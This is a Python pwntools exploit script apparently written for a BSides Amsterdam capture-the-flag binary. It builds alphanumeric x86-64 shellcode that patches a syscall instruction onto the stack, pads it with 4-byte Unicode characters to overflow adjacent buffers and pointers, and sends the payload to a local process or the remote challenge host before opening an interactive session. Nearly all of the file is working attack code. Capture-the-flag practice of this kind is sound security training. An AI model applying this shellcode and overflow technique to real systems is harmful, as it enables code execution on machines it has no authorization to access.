#!/usr/bin/env python3
from pwn import *
import re

context.binary = elf = ELF('./binary')
if args.GDB:
    p = gdb.debug(elf.path, '''
        b *main+228
        c
    ''')
else:
    if args.REMOTE:
        # p = remote('localhost', 1337)
        p = remote('3bb254743176318e.bsidesams.ctf.place', 1337, ssl=True)
    else:
        p = process(aslr=True)

# https://nets.ec/Alphanumeric_shellcode#The_Syscall
shellcode = """
push 0x72
push rsp
pop rcx
pop rax         /* rax = 0x72 */

xor ax, 0x4172  /* rax = 0x4100 */
xor ax, 0x4972  /* rax = 0x0872 */
push rax
pop rdi         /* rdi = 0x0872 */

movsxd rsi, dword ptr [rcx + rdi*1]
xor dword ptr [rcx + rdi*1], esi
push 0x3030474a
pop rax
xor eax, 0x30304245
push rax
pop rax
movsxd rsi, dword ptr [rcx]
/* This writes `syscall` to stack offset 0x872 (end of our shellcode) */
xor dword ptr [rcx + rdi*1], esi

movsxd rsi, dword ptr [rcx + 0x30]
xor dword ptr [rcx + 0x30], esi
movsxd rsi, dword ptr [rcx + 0x34]
xor dword ptr [rcx + 0x34], esi

movsxd rdi, dword ptr [rcx + 0x30]
movsxd rsi, dword ptr [rcx + 0x30]
push rdi
pop rdx

push 0x50545061
pop rax
xor eax, 0x3138364e
xor dword ptr [rcx + 0x30], eax

push 0x61616150
pop rax
xor eax, 0x61616137
xor dword ptr [rcx + 0x34], eax
xor rdi, qword ptr [rcx + 0x30]

pop rax
push rdi

push 0x58
movsxd rdi, dword ptr [rcx]
xor rdi, qword ptr [rcx]
pop rax
push rsp
xor rdi, qword ptr [rcx]
xor al, 0x63
"""
asm_shellcode = asm(shellcode)
assert all((re.match(r'\w', chr(b)) for b in asm_shellcode)), \
    "Shellcode contains non-alphanumeric bytes"

payload = flat([
    # Offset by `data` + `unused` length, and 2 pointers. Then each '𐀀' = 4 bytes
    '𐀀' * ((1000 + 1000 + 8 + 8) // 4),
    asm_shellcode
])

print(payload.decode())

with open('payload', 'wb') as f:
    f.write(payload)
p.sendline(payload)

p.interactive()
